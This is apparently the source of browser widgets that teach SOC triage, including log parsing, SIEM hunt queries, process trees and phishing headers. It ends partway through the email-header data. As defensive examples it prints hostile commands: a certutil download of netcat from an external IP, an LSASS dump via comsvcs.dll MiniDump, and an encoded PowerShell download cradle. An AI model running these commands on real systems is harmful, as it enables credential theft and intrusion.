/* SOC L1 widgets: triage practice, frameworks, logs, Windows events, SIEM queries, process trees,
   email headers, IOC tools, beaconing, ransomware timeline, shift simulator, ticket builder. */
(() => {
  const W = window.ATLAS.widgets;
  const esc = s => String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  const head = (t, k = 'try it') => `<div class="w-h"><b>${t}</b><span>${k}</span></div>`;
  const ic = s => esc(s).replace(/`([^`]+)`/g, '<code>$1</code>').replace(/\*\*([^*]+)\*\*/g, '<b>$1</b>');
  const shuffle = a => { const b = a.slice(); for (let i = b.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); [b[i], b[j]] = [b[j], b[i]]; } return b; };
  const copy = (txt, btn) => { const done = () => { const o = btn.textContent; btn.textContent = 'Copied ✓'; setTimeout(() => btn.textContent = o, 1400); }; if (navigator.clipboard) navigator.clipboard.writeText(txt).then(done, () => { btn.textContent = 'Copy blocked'; }); };
  const VNAME = { tp: 'True positive', btp: 'Benign true positive', fp: 'False positive' };

  /* 1. Quick verdict practice */
  W.verdict = el => {
    const S = [
      ['EDR: **mimikatz.exe** ran on a finance laptop at 23:50. No red-team exercise is scheduled and the user is not in IT.', 'tp', 'A credential-dumping tool on a normal user\'s laptop with no authorisation = real attack. Escalate, isolate.'],
      ['IDS: "SQL injection attempt" on `/search?q=O\'Brien union jack flag`. A shopper on a home connection, normal 200 response, then they bought a flag.', 'fp', 'The apostrophe and the word "union" fooled the signature. Nothing malicious happened.'],
      ['Port scan from 10.10.5.20, the security team\'s approved vulnerability scanner, during its scheduled Tuesday 01:00-04:00 window.', 'btp', 'The scan is real and the alert is accurate, but it is authorised.'],
      ['Impossible travel: Chennai then Frankfurt in 15 minutes. The Frankfurt IP is the company\'s own web proxy exit, same laptop, MFA approved.', 'fp', 'Nobody travelled. The rule misread the proxy egress as a location.'],
      ['New local admin "support2" created on a server at 03:10 from an RDP session coming from an internet IP. No change ticket.', 'tp', 'Backdoor account created by someone who got in over exposed RDP.'],
      ['PsExec used by the IT admin account to push patches to 40 PCs, matching change ticket CHG-5521 and the patch window.', 'btp', 'PsExec is also an attacker tool, but here it is the approved admin doing approved work.'],
      ['30 failed logons for svc_sql every 5 minutes since yesterday\'s password rotation, all from the app server that uses it.', 'btp', 'The failures are real, the cause is a stale saved password. Not an attack; tell the app owner.'],
      ['Antivirus flagged "EICAR-Test-File" on the security team\'s test VM during an antivirus health check.', 'btp', 'EICAR is a harmless test string made to trigger AV. Expected and authorised.'],
      ['Twelve MFA push denials for a user between 02:01 and 02:12, then an approval at 02:13. The user says they were asleep.', 'tp', 'MFA fatigue attack. The password is already stolen. Revoke sessions, reset, escalate.'],
      ['DLP: "credit card numbers in email". The "numbers" are product SKU codes in an order export to a supplier that happen to pass the Luhn check.', 'fp', 'The pattern matched by accident; no card data was involved.']
    ];
    let order = shuffle(S), i = 0, score = 0, answered = false;
    el.classList.add('widget');
    el.innerHTML = `${head('Quick verdicts: 10 alerts', 'practice')}<div class="w-row"><span class="w-small" id="vdS"></span></div><div class="vd-card" id="vdQ"></div>
      <div class="w-row" id="vdB"><button class="w-btn" data-v="tp">✅ True positive</button><button class="w-btn" data-v="btp">🟢 Benign true positive</button><button class="w-btn" data-v="fp">⚪ False positive</button></div><div class="osi-info" id="vdA" hidden></div><div class="w-row"><button class="w-btn on" id="vdN" hidden>Next alert ▶</button></div>`;
    const Q = el.querySelector('#vdQ'), A = el.querySelector('#vdA'), N = el.querySelector('#vdN'), St = el.querySelector('#vdS');
    const show = () => {
      answered = false; A.hidden = true; N.hidden = true;
      el.querySelectorAll('[data-v]').forEach(b => { b.disabled = false; b.classList.remove('on'); });
      if (i >= order.length) { Q.innerHTML = `<b>Done: ${score}/${order.length}.</b> ${score >= 9 ? 'Sharp triage. 🏆' : score >= 6 ? 'Good. The FP vs benign split trips everyone up at first.' : 'Re-read the verdict table above and try again.'}`; el.querySelector('#vdB').hidden = true; N.hidden = false; N.textContent = 'Play again'; St.textContent = ''; return; }
      el.querySelector('#vdB').hidden = false;
      Q.innerHTML = `<span class="vd-n">Alert ${i + 1} of ${order.length}</span>${ic(order[i][0])}`;
      St.textContent = `Score ${score}/${i}`;
    };
    el.querySelectorAll('[data-v]').forEach(b => b.onclick = () => {
      if (answered) return; answered = true;
      const s = order[i], ok = b.dataset.v === s[1]; if (ok) score++;
      el.querySelectorAll('[data-v]').forEach(x => { x.disabled = true; if (x.dataset.v === s[1]) x.classList.add('on'); });
      A.hidden = false; A.innerHTML = `${ok ? '✅ Correct.' : `❌ It is <b>${VNAME[s[1]]}</b>.`} ${ic(s[2])}`;
      i++; N.hidden = false; N.textContent = i >= order.length ? 'See result' : 'Next alert ▶'; St.textContent = `Score ${score}/${i}`;
    });
    N.onclick = () => { if (i >= order.length && N.textContent === 'Play again') { order = shuffle(S); i = 0; score = 0; } show(); };
    show();
  };

  /* 2. Kill chain ordering game */
  W.killorder = el => {
    const K = [
      ['Reconnaissance', 'Finds HR staff names and the email format on LinkedIn', 'TA0043'],
      ['Weaponization', 'Builds a fake CV as a Word file with a malicious macro', 'TA0042'],
      ['Delivery', 'Emails the "CV" to the HR team', 'TA0001 · T1566.001'],
      ['Exploitation', 'HR opens it and clicks "Enable content", the macro runs', 'TA0002 · T1204.002'],
      ['Installation', 'Malware adds a Run key so it starts at every logon', 'TA0003 · T1547.001'],
      ['Command & Control', 'The laptop starts calling 203.0.113.9 every minute', 'TA0011 · T1071.001'],
      ['Actions on objectives', 'Payroll files are zipped and uploaded to the attacker', 'TA0010 · T1041']
    ];
    let pool, placed, miss;
    el.classList.add('widget');
    el.innerHTML = `${head('Put the attack in order', 'game')}<p class="w-small">Tap the event that happened <b>next</b>. Each correct pick reveals its kill chain stage and ATT&CK reference.</p><ol class="ko-line" id="koL"></ol><div class="ko-pool" id="koP"></div><div class="w-out" id="koO"></div>`;
    const L = el.querySelector('#koL'), Pp = el.querySelector('#koP'), O = el.querySelector('#koO');
    const draw = () => {
      L.innerHTML = placed.map(k => `<li class="fade"><b>${k[0]}</b><span>${esc(k[1])}</span><small>${k[2]}</small></li>`).join('');
      Pp.innerHTML = pool.map((k, j) => `<button class="w-btn" data-j="${j}">${esc(k[1])}</button>`).join('');
      Pp.querySelectorAll('button').forEach(b => b.onclick = () => {
        const k = pool[+b.dataset.j];
        if (k === K[placed.length]) { placed.push(k); pool.splice(+b.dataset.j, 1); O.textContent = placed.length === K.length ? `🎉 Complete with ${miss} mistake${miss === 1 ? '' : 's'}. Notice: the SOC can catch this at Delivery (email filter), Exploitation (Word → child process), Installation (Run key), C2 (beaconing) or Actions (big upload). Earlier is cheaper.` : `✅ ${k[0]}`; draw(); }
        else { miss++; b.classList.add('shake'); setTimeout(() => b.classList.remove('shake'), 400); O.textContent = `Not yet. Hint: the next stage is "${K[placed.length][0]}".`; }
      });
    };
    const reset = () => { pool = shuffle(K); placed = []; miss = 0; O.textContent = 'Start with what the attacker does before touching the victim.'; draw(); };
    const r = document.createElement('div'); r.className = 'w-row'; r.innerHTML = '<button class="w-btn">Shuffle again</button>'; r.firstChild.onclick = reset; el.appendChild(r);
    reset();
  };

  /* 3. Pyramid of Pain */
  W.pyramid = el => {
    const P = [
      ['Hash values', 'Trivial', '`44d88612fea8a8f36de82e1278abb02f`', 'Change one byte of the file and the hash is new. Blocking hashes stops only that exact copy.', '#9ee6c9'],
      ['IP addresses', 'Easy', '`203.0.113.77`', 'Attackers rent a new VPS or use a VPN/proxy in minutes.', '#c3eaa0'],
      ['Domain names', 'Simple', '`micros0ft-support.com`', 'A new domain costs a few dollars and minutes, though it takes a little setup.', '#f3e08f'],
      ['Network / host artifacts', 'Annoying', 'A strange User-Agent, a registry key name, a mutex, a URL pattern like `/gate.php`', 'The attacker has to change their tooling configuration and redeploy.', '#f7c48d'],
      ['Tools', 'Challenging', 'Mimikatz, Cobalt Strike, rclone, AdFind', 'Detecting the tool itself (not its hash) forces them to find or write new tools.', '#f4a08c'],
      ['TTPs', 'Tough!', 'Dumping LSASS memory, Office spawning PowerShell, staging data before upload', 'Detect the behaviour and they must change HOW they operate. That is real pain.', '#e8818f']
    ];
    const y0 = 312, bh = 50, half = y => 280 * (y - 12) / 300;
    el.classList.add('widget');
    el.innerHTML = `${head('Pyramid of Pain (David Bianco)', 'tap a level')}
      <svg viewBox="0 0 600 320" class="pyr" role="img" aria-label="Pyramid of Pain">${P.map((p, i) => { const yb = y0 - i * bh, yt = yb - bh, wb = half(yb), wt = half(yt); return `<g data-i="${i}" tabindex="0" role="button" aria-label="${p[0]}"><polygon points="${300 - wb},${yb} ${300 + wb},${yb} ${300 + wt},${yt} ${300 - wt},${yt}" fill="${p[4]}" stroke="var(--surface)" stroke-width="3"/><text x="300" y="${yb - 20}" text-anchor="middle" font-size="${i === 5 ? 12 : 14.5}" font-weight="700" fill="#1a1d24">${i === 3 ? 'Artifacts' : p[0]}</text>${i < 4 ? `<text x="300" y="${yb - 6}" text-anchor="middle" font-size="11" fill="#1a1d24" opacity=".75">${p[1]}</text>` : ''}</g>`; }).join('')}</svg>
      <div class="osi-info" id="pyI">Bottom = easy for attackers to change. Top = painful. Tap a level.</div>`;
    const I = el.querySelector('#pyI');
    const show = i => { const p = P[i]; el.querySelectorAll('.pyr g').forEach(g => g.classList.toggle('on', +g.dataset.i === i)); I.innerHTML = `<b>${p[0]}</b> <span class="chip">${p[1]} for the attacker to change</span><br>Example: ${ic(p[2])}<br>${ic(p[3])}`; };
    el.querySelectorAll('.pyr g').forEach(g => { g.onclick = () => show(+g.dataset.i); g.onkeydown = e => { if (e.key === 'Enter') show(+g.dataset.i); }; });
  };

  /* 4. Log line anatomy */
  W.logparse = el => {
    const L = {
      ssh: { t: 'SSH auth.log', tok: [
        ['Dec  2 02:14:05', 'Timestamp', 'Server local time. No year and no time zone! Check the server\'s zone before building a timeline.'],
        ['web01', 'Host', 'The server that wrote the log.'],
        ['sshd[915]:', 'Process [PID]', 'The SSH service, process ID 915.'],
        ['Failed password', 'Result', 'The login failed.'],
        ['for invalid user admin', 'Username', '"invalid user" = there is no account called admin on this box. Bots guess common names.'],
        ['from 203.0.113.77', 'Source IP', 'Where the attempt came from. Look it up (AbuseIPDB, GreyNoise).'],
        ['port 51242', 'Source port', 'Random high port on the attacker\'s side. Not interesting.'],
        ['ssh2', 'Protocol', 'SSH version 2.']],
        v: 'One line is noise. 400 of these in 5 minutes from one IP = brute force. Next check: did that IP ever get "Accepted password"?' },
      web: { t: 'Web access.log', tok: [
        ['203.0.113.50', 'Client IP', 'Who sent the request.'],
        ['- -', 'Ident / user', 'Usually empty. The second dash would be the username for HTTP basic auth.'],
        ['[02/Dec/2026:09:41:12 +0530]', 'Time + zone', '+0530 = India time. Good logs carry the offset.'],
        ['"GET /products.php?id=1%27%20OR%201=1--%20 HTTP/1.1"', 'Request', 'URL-decoded: `id=1\' OR 1=1-- `. A classic SQL injection test.'],
        ['500', 'Status', 'Server error: the quote broke the database query. A strong hint the parameter is injectable.'],
        ['1337', 'Bytes', 'Size of the response.'],
        ['"-"', 'Referer', 'No referring page: nobody clicked a link on the site to get here.'],
        ['"sqlmap/1.8.11#stable (https://sqlmap.org)"', 'User agent', 'The tool names itself: sqlmap. Attackers can fake this, so never rely on it alone.']],
        v: 'Automated SQL injection scanning. Check how many requests came from this IP, whether any returned 200 with unusually large sizes (data leaking), and whether the WAF blocked them. Escalate if anything succeeded.' },
      win: { t: 'Windows 4625', tok: [
        ['2026-12-02T20:44:05Z', 'Timestamp', 'UTC (the Z). Easy to line up with other logs.'],
        ['DC01', 'Host', 'The domain controller that checked the password.'],
        ['EventID=4625', 'Event', 'Failed logon.'],
        ['LogonType=10', 'Logon type', 'RDP. Someone is trying Remote Desktop.'],
        ['TargetUser=ACME\\r.kumar', 'Account', 'A real domain user is being targeted.'],
        ['Status=0xC000006D', 'Status', 'Generic "bad username or password".'],
        ['SubStatus=0xC000006A', 'Sub status', 'The user exists; the password was wrong.'],
        ['WorkstationName=kali', 'Workstation', 'The attacker\'s machine name leaked: Kali Linux. A careless attacker, or a pentest.'],
        ['SourceIP=203.0.113.77', 'Source IP', 'An internet IP hitting RDP. Why is RDP reachable from outside at all?']],
        v: 'RDP brute force from the internet against a real user. Block the IP, look for any 4624 type 10 success from it, and flag the exposed RDP.' },
      fw: { t: 'Firewall', tok: [
        ['date=2026-12-02 time=03:12:44', 'Timestamp', 'Firewall local time.'],
        ['devname=FW01', 'Device', 'Which firewall.'],
        ['action=deny', 'Action', 'Blocked. Good, but why was something inside trying?'],
        ['proto=6', 'Protocol', 'IP protocol 6 = TCP (17 = UDP, 1 = ICMP).'],
        ['srcip=10.20.4.31', 'Source', 'An INTERNAL laptop started this connection (outbound).'],
        ['srcport=50122', 'Source port', 'Random client port.'],
        ['dstip=198.51.100.66', 'Destination', 'External IP. Check its reputation.'],
        ['dstport=4444', 'Destination port', '4444 is the default Metasploit listener port. Normal software rarely uses it.'],
        ['policyid=0', 'Policy', 'Policy 0 = the implicit deny at the bottom of the rule list.'],
        ['sentbyte=0', 'Bytes sent', 'Nothing left the network.']],
        v: 'An internal laptop trying to reach port 4444 at 3 AM looks like a reverse shell calling home. Blocked this time, but the laptop is probably infected: check EDR on 10.20.4.31 and escalate.' }
    };
    let cur = 'ssh';
    el.classList.add('widget');
    el.innerHTML = `${head('Read a log line', 'tap each part')}<div class="w-row" id="lpT">${Object.entries(L).map(([k, v], j) => `<button class="w-btn ${j ? '' : 'on'}" data-k="${k}">${v.t}</button>`).join('')}</div><div class="lp-line" id="lpL"></div><div class="osi-info" id="lpI"></div><div class="w-row"><button class="w-btn" id="lpV">What does it mean? (verdict)</button></div>`;
    const Ln = el.querySelector('#lpL'), I = el.querySelector('#lpI');
    const draw = () => {
      const d = L[cur];
      Ln.innerHTML = d.tok.map((t, i) => `<button class="lp-t" data-i="${i}" style="--h:${(i * 47) % 360}">${esc(t[0])}</button>`).join(' ');
      I.innerHTML = 'Tap any coloured part of the line.';
      Ln.querySelectorAll('.lp-t').forEach(b => b.onclick = () => { Ln.querySelectorAll('.lp-t').forEach(x => x.classList.toggle('on', x === b)); const t = d.tok[+b.dataset.i]; I.innerHTML = `<b>${t[1]}</b>: ${ic(t[2])}`; });
    };
    el.querySelectorAll('#lpT button').forEach(b => b.onclick = () => { cur = b.dataset.k; el.querySelectorAll('#lpT button').forEach(x => x.classList.toggle('on', x === b)); draw(); });
    el.querySelector('#lpV').onclick = () => { I.innerHTML = `<b>Analyst verdict:</b> ${ic(L[cur].v)}`; };
    draw();
  };

  /* 5. Windows event ID decoder + story */
  W.eventid = el => {
    const E = window.ATLAS.eventIds || [];
    const common = [4624, 4625, 4672, 4688, 4698, 4720, 4732, 4740, 4769, 7045, 1102, 4104];
    el.classList.add('widget');
    el.innerHTML = `${head('Event ID decoder', 'type or tap')}<div class="w-row"><input class="w-in" id="eiI" value="4625" inputmode="numeric" aria-label="Event ID" style="width:120px"><span class="w-small">or tap:</span></div><div class="w-row eid-chips">${common.map(n => `<button class="w-btn" data-n="${n}">${n}</button>`).join('')}</div><div class="eid-card" id="eiC"></div>
      <div class="eid-story"><b>Read the story.</b> These events appeared on server FIN-SRV-02 overnight. What happened?
      <ol class="tl">${[['02:10-02:13', '4625 × 37', 'r.kumar, logon type 10, from 203.0.113.77'], ['02:14', '4624', 'r.kumar, logon type 10, from 203.0.113.77'], ['02:14', '4672', 'special privileges assigned to r.kumar'], ['02:16', '4720', 'account "helpdesk2" created'], ['02:16', '4732', 'helpdesk2 added to Administrators'], ['02:31', '1102', 'Security log cleared']].map(r => `<li><span>${r[0]}</span><b>${r[1]}</b><small>${r[2]}</small></li>`).join('')}</ol>
      <div class="opts" id="eiO">${['A user forgot their password; IT reset it and tidied up', 'RDP brute force succeeded, the attacker created a backdoor admin and wiped the logs', 'Windows Update installed a patch', 'A password spray that failed everywhere'].map((o, i) => `<button class="opt" data-i="${i}">${o}</button>`).join('')}</div><div class="w-small" id="eiR"></div></div>`;
    const I = el.querySelector('#eiI'), C = el.querySelector('#eiC');
    const show = n => {
      const e = E.find(x => x[0] === +n);
      C.innerHTML = e ? `<div class="eid-top"><b class="eid-n">${e[0]}</b><div><b>${esc(e[2])}</b><small>${esc(e[1])} log${e[5] ? ` · ATT&CK ${esc(e[5])}` : ''}</small></div></div><p><b>Why it matters:</b> ${ic(e[3])}</p><p><b>What to check:</b> ${ic(e[4])}</p>`
        : `<p>${/^\d+$/.test(n) ? `Event ${esc(n)} is not in this cheat sheet. Search it on learn.microsoft.com or ultimatewindowssecurity.com.` : 'Type an event ID number.'}</p>`;
      el.querySelectorAll('[data-n]').forEach(b => b.classList.toggle('on', b.dataset.n === String(n)));
    };
    I.oninput = () => show(I.value.trim());
    el.querySelectorAll('[data-n]').forEach(b => b.onclick = () => { I.value = b.dataset.n; show(b.dataset.n); });
    el.querySelectorAll('#eiO .opt').forEach(b => b.onclick = () => {
      el.querySelectorAll('#eiO .opt').forEach(x => { x.disabled = true; if (x.dataset.i === '1') x.classList.add('right'); });
      if (b.dataset.i !== '1') b.classList.add('wrong');
      el.querySelector('#eiR').innerHTML = 'Failures (4625) → success over RDP (4624 type 10) → admin rights (4672) → new user (4720) → made admin (4732) → evidence wiped (1102). Priority 1: isolate the server, disable helpdesk2 and r.kumar, escalate.';
    });
    show(4625);
  };

  /* 6. SIEM query playground */
  W.queries = el => {
    const H = [
      { t: 'Brute force: failed logons per IP',
        spl: 'index=wineventlog EventCode=4625\n| stats count AS failures, dc(user) AS users BY src_ip\n| where failures > 10\n| sort - failures',
        kql: 'SecurityEvent\n| where TimeGenerated > ago(24h)\n| where EventID == 4625\n| summarize failures = count(), users = dcount(TargetUserName) by IpAddress\n| where failures > 10\n| order by failures desc',
        wz: 'data.win.system.eventID: 4625\n→ Visualize: count, split by data.win.eventdata.ipAddress\n(Linux SSH: rule.groups: authentication_failed and data.srcip: *)',
        cols: ['source IP', 'failures', 'users'], rows: [['203.0.113.77', '412', '3'], ['198.51.100.20', '57', '57']],
        say: 'Row 1: hundreds of tries on 3 users = brute force. Row 2: one try for each of 57 users = password spraying.' },
      { t: 'RDP logons from the internet',
        spl: 'index=wineventlog EventCode=4624 Logon_Type=10\n| where NOT cidrmatch("10.0.0.0/8", src_ip)\n| table _time, user, src_ip, host',
        kql: 'SecurityEvent\n| where EventID == 4624 and LogonType == 10\n| where not(ipv4_is_private(IpAddress))\n| project TimeGenerated, Account, IpAddress, Computer',
        wz: 'data.win.system.eventID: 4624 and data.win.eventdata.logonType: 10',
        cols: ['time', 'user', 'source IP', 'host'], rows: [['02:14:07', 'ACME\\r.kumar', '203.0.113.77', 'FIN-SRV-02']],
        say: 'Any public IP here deserves a question: why is RDP reachable from the internet?' },
      { t: 'Encoded PowerShell',
        spl: 'index=sysmon EventCode=1 Image="*\\\\powershell.exe"\n    (CommandLine="* -enc*" OR CommandLine="*-EncodedCommand*")\n| table _time, host, User, ParentImage, CommandLine',
        kql: 'DeviceProcessEvents\n| where FileName =~ "powershell.exe"\n| where ProcessCommandLine has_any ("-enc", "-EncodedCommand")\n| project Timestamp, DeviceName, AccountName,\n          InitiatingProcessFileName, ProcessCommandLine',
        wz: 'data.win.system.eventID: 1 and data.win.eventdata.image: *powershell.exe\n(then search the commandLine field for -enc)',
        cols: ['host', 'parent', 'command line'], rows: [['FIN-LT-042', 'WINWORD.EXE', 'powershell -nop -w hidden -enc SQBFAFgA…'], ['IT-ADM-01', 'svchost.exe', 'powershell -enc …(SCCM inventory script)']],
        say: 'Same pattern, different stories: Word as the parent is malicious; the IT management agent is known-good. Context decides.' },
      { t: 'New member of Administrators',
        spl: 'index=wineventlog EventCode=4732 Group_Name="Administrators"\n| table _time, host, src_user, member',
        kql: 'SecurityEvent\n| where EventID == 4732 and TargetUserName == "Administrators"\n| project TimeGenerated, Computer, SubjectUserName, MemberName',
        wz: 'data.win.system.eventID: 4732',
        cols: ['time', 'host', 'by', 'member added'], rows: [['02:16:40', 'FIN-SRV-02', 'r.kumar', 'helpdesk2']],
        say: 'Match each row with a change ticket. No ticket = escalate.' },
      { t: 'Logs cleared',
        spl: 'index=wineventlog (EventCode=1102 OR EventCode=104)\n| table _time, host, user',
        kql: 'SecurityEvent\n| where EventID == 1102\n| project TimeGenerated, Computer, Account',
        wz: 'data.win.system.eventID: 1102 or data.win.system.eventID: 104',
        cols: ['time', 'host', 'account'], rows: [['02:31:02', 'FIN-SRV-02', 'r.kumar']],
        say: 'On a server outside a change window, this is a high-severity alert on its own.' },
      { t: 'SSH brute force (Linux)',
        spl: 'index=linux sourcetype=linux_secure "Failed password"\n| rex "from (?<src_ip>\\d+\\.\\d+\\.\\d+\\.\\d+)"\n| stats count BY src_ip\n| where count > 20',
        kql: 'Syslog\n| where ProcessName == "sshd" and SyslogMessage has "Failed password"\n| extend src_ip = extract(@"from (\\d+\\.\\d+\\.\\d+\\.\\d+)", 1, SyslogMessage)\n| summarize count() by src_ip\n| where count_ > 20',
        wz: 'rule.groups: authentication_failed and predecoder.program_name: sshd',
        cols: ['source IP', 'count'], rows: [['203.0.113.77', '412']],
        say: 'rex / extract pull the IP out of raw text when the parser did not. Then the usual count + threshold.' }
    ];
    const LANG = { spl: 'Splunk SPL', kql: 'Sentinel / Defender KQL', wz: 'Wazuh (Discover)' };
    let h = 0, lang = 'spl';
    el.classList.add('widget');
    el.innerHTML = `${head('SIEM hunt playground', 'pick a hunt')}<div class="w-row" id="qH"></div><div class="w-row" id="qL"></div><pre class="q-code" id="qC"></pre><div class="w-row"><button class="w-btn" id="qCp">Copy query</button><span class="w-small">Field names vary between companies. Check your data model before pasting.</span></div><div class="tbl-wrap"><table><thead id="qTh"></thead><tbody id="qTb"></tbody></table></div><div class="osi-info" id="qS"></div>`;
    const draw = () => {
      const x = H[h];
      el.querySelector('#qH').innerHTML = H.map((y, i) => `<button class="w-btn ${i === h ? 'on' : ''}" data-h="${i}">${y.t}</button>`).join('');
      el.querySelector('#qL').innerHTML = Object.entries(LANG).map(([k, v]) => `<button class="w-btn ${k === lang ? 'on' : ''}" data-l="${k}">${v}</button>`).join('');
      el.querySelector('#qC').textContent = x[lang];
      el.querySelector('#qTh').innerHTML = `<tr>${x.cols.map(c => `<th>${c}</th>`).join('')}</tr>`;
      el.querySelector('#qTb').innerHTML = x.rows.map(r => `<tr>${r.map(c => `<td><code>${esc(c)}</code></td>`).join('')}</tr>`).join('');
      el.querySelector('#qS').innerHTML = `<b>Sample result.</b> ${esc(x.say)}`;
      el.querySelectorAll('[data-h]').forEach(b => b.onclick = () => { h = +b.dataset.h; draw(); });
      el.querySelectorAll('[data-l]').forEach(b => b.onclick = () => { lang = b.dataset.l; draw(); });
    };
    el.querySelector('#qCp').onclick = e => copy(H[h][lang], e.target);
    draw();
  };

  /* 7. Process tree spotter */
  W.proctree = el => {
    const T = {
      macro: { t: 'Invoice email', n: [
        [0, 'explorer.exe', '', 0, 'The Windows desktop shell. Parent of most things a user starts. Normal.'],
        [1, 'OUTLOOK.EXE', '', 0, 'User opened Outlook. Normal.'],
        [2, 'WINWORD.EXE', '"…\\Content.Outlook\\X1\\Invoice_Nov.docm"', 0, 'Word opening an email attachment. Normal by itself, but .docm means the file contains macros.'],
        [3, 'cmd.exe', '/c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4A…', 1, 'Word should never start a command shell. This is the macro running: T1204.002 + T1059.'],
        [4, 'powershell.exe', '-nop -w hidden -enc SQBFAFgAIAAoAE4A…', 1, 'Hidden window + encoded command. Decodes to IEX (New-Object Net.WebClient).DownloadString(…): a download cradle.'],
        [5, 'rundll32.exe', 'C:\\Users\\Public\\upd.dll,Start', 1, 'Running a DLL from C:\\Users\\Public: the second-stage malware.']] },
      fake: { t: 'Fake svchost', n: [
        [0, 'wininit.exe', '', 0, 'Starts core services at boot. Normal.'],
        [1, 'services.exe', '', 0, 'The Service Control Manager. The ONLY normal parent of svchost.exe.'],
        [2, 'svchost.exe', '-k netsvcs  (C:\\Windows\\System32)', 0, 'Real svchost: child of services.exe, from System32, with a -k group.'],
        [0, 'explorer.exe', '', 0, 'User desktop. Normal.'],
        [1, 'chrome.exe', '', 0, 'Browser. Normal.'],
        [1, 'svchost.exe', '(C:\\Users\\Public\\svchost.exe)', 1, 'svchost started by explorer, from Users\\Public, with no -k. Malware wearing a costume (T1036 Masquerading).']] },
      web: { t: 'Web server', n: [
        [0, 'services.exe', '', 0, 'Service Control Manager. Normal.'],
        [1, 'w3wp.exe', '-ap "ShopAppPool"', 0, 'IIS worker process serving the website. Normal.'],
        [2, 'cmd.exe', '/c whoami', 1, 'A web server launching cmd.exe and running whoami = someone is using a web shell (T1505.003). whoami is the first thing attackers type.'],
        [2, 'cmd.exe', '/c certutil -urlcache -split -f http://198.51.100.23/nc.exe C:\\inetpub\\temp\\nc.exe', 1, 'Downloading netcat with certutil (a LOLBin) into the web folder. Escalation is overdue.']] },
      lsass: { t: 'Password theft', n: [
        [0, 'explorer.exe', '', 0, 'User desktop. Normal.'],
        [1, 'cmd.exe', '(run as administrator)', 0, 'An admin prompt. Could be legitimate IT work. Watch what it runs.'],
        [2, 'tasklist.exe', '/fi "imagename eq lsass.exe"', 1, 'Looking up the process ID of LSASS, the process that holds logged-on passwords. Setting up a dump.'],
        [2, 'rundll32.exe', 'C:\\Windows\\System32\\comsvcs.dll, MiniDump 692 C:\\Windows\\Temp\\d.dmp full', 1, 'Dumping LSASS (PID 692) memory to a file using a built-in DLL: T1003.001. Credentials will be cracked or reused.']] }
    };
    let cur = 'macro', done = false;
    el.classList.add('widget');
    el.innerHTML = `${head('Spot the bad process', 'tap the first suspicious one')}<div class="w-row" id="ptT">${Object.entries(T).map(([k, v], j) => `<button class="w-btn ${j ? '' : 'on'}" data-k="${k}">${v.t}</button>`).join('')}</div><div class="pt" id="ptN"></div><div class="osi-info" id="ptI">Tap the <b>first</b> process that should not be there.</div><div class="w-row"><button class="w-btn" id="ptR">Reveal all</button></div>`;
    const N = el.querySelector('#ptN'), I = el.querySelector('#ptI');
    const draw = () => {
      done = false;
      N.innerHTML = T[cur].n.map((n, i) => `<button class="pt-n" data-i="${i}" style="--d:${n[0]}"><b>${esc(n[1])}</b>${n[2] ? `<code>${esc(n[2])}</code>` : ''}</button>`).join('');
      I.innerHTML = 'Tap the <b>first</b> process that should not be there.';
      N.querySelectorAll('.pt-n').forEach(b => b.onclick = () => {
        const list = T[cur].n, i = +b.dataset.i, n = list[i], first = list.findIndex(x => x[3]);
        if (!done) {
          done = true;
          if (n[3] && i === first) I.innerHTML = `✅ <b>Spot on.</b> ${esc(n[4])}`;
          else if (n[3]) I.innerHTML = `🟡 <b>Malicious, but something earlier was already wrong:</b> ${esc(list[first][1])}. ${esc(n[4])}`;
          else I.innerHTML = `❌ <b>${esc(n[1])} is normal here.</b> ${esc(n[4])} Try again or press Reveal all.`;
          if (!n[3]) done = false;
          b.classList.add(n[3] ? 'bad' : 'ok');
        } else { I.innerHTML = `<b>${esc(n[1])}</b>: ${esc(n[4])}`; }
      });
    };
    el.querySelectorAll('#ptT button').forEach(b => b.onclick = () => { cur = b.dataset.k; el.querySelectorAll('#ptT button').forEach(x => x.classList.toggle('on', x === b)); draw(); });
    el.querySelector('#ptR').onclick = () => { done = true; N.querySelectorAll('.pt-n').forEach((b, i) => b.classList.add(T[cur].n[i][3] ? 'bad' : 'ok')); I.innerHTML = 'Red = malicious, green = normal. Tap any process for the reason.'; };
    draw();
  };

  /* 8. Email header analyzer */
  W.header = el => {
    const H = {
      bad: { t: 'Suspicious email', lines: [
        'Return-Path: <bounce@mailer-x7.top>',
        'Received: from mailer-x7.top (unknown [203.0.113.45])',
        '    by mx1.acme-retail.com with ESMTPS; Tue, 2 Dec 2026 09:14:03 +0530',
        'Authentication-Results: mx1.acme-retail.com;',
        '    spf=pass (sender IP is 203.0.113.45) smtp.mailfrom=mailer-x7.top;',
        '    dkim=none (message not signed);',
        '    dmarc=fail action=none header.from=acme-retail.com',
        'From: "Acme IT Helpdesk" <it-support@acme-retail.com>',
        'Reply-To: <acme.helpdesk.verify@gmail.com>',
        'To: <r.kumar@acme-retail.com>',
        'Subject: [Action Required] Your password expires today',
        'Message-ID: <20261202034358.1A2B@mailer-x7.top>',
        'X-Mailer: PHPMailer 6.9.1'],
        f: [
          [0, '❌', 'Return-Path is mailer-x7.top, not acme-retail.com', 'The envelope sender (where bounces go) is a random .top domain.'],
          [1, '❌', 'First Received hop: 203.0.113.45 "unknown"', 'The bottom-most Received line is where the email really started. Not our mail servers.'],
          [4, '⚠️', 'SPF = pass… but for mailer-x7.top', 'SPF only proves the server may send for the Return-Path domain. The attacker owns that domain, so of course it passes.'],
          [5, '❌', 'DKIM = none', 'Real Acme mail is always signed by acme-retail.com.'],
          [6, '❌', 'DMARC = fail, action = none', 'Neither SPF nor DKIM aligns with acme-retail.com, so DMARC fails. But Acme\'s DMARC policy is p=none, so the mail was still delivered. Recommend quarantine/reject.'],
          [7, '❌', 'From spoofs our own domain', 'The visible From is it-support@acme-retail.com: pure spoofing, which only DMARC enforcement stops.'],
          [8, '❌', 'Reply-To is a Gmail address', 'Any reply goes to the attacker.'],
          [10, '⚠️', 'Urgent subject', 'Pressure tactic: "expires today".'],
          [11, '⚠️', 'Message-ID from mailer-x7.top', 'Generated by the attacker\'s server, not Microsoft 365.'],
          [12, '⚠️', 'X-Mailer: PHPMailer', 'A PHP script sent it: common in bulk phishing kits.']],
        v: 'Phishing, spoofing our own domain. Purge from all mailboxes, block mailer-x7.top and 203.0.113.45, check who clicked, and raise the DMARC p=none finding.' },
      good: { t: 'Legit email', lines: [
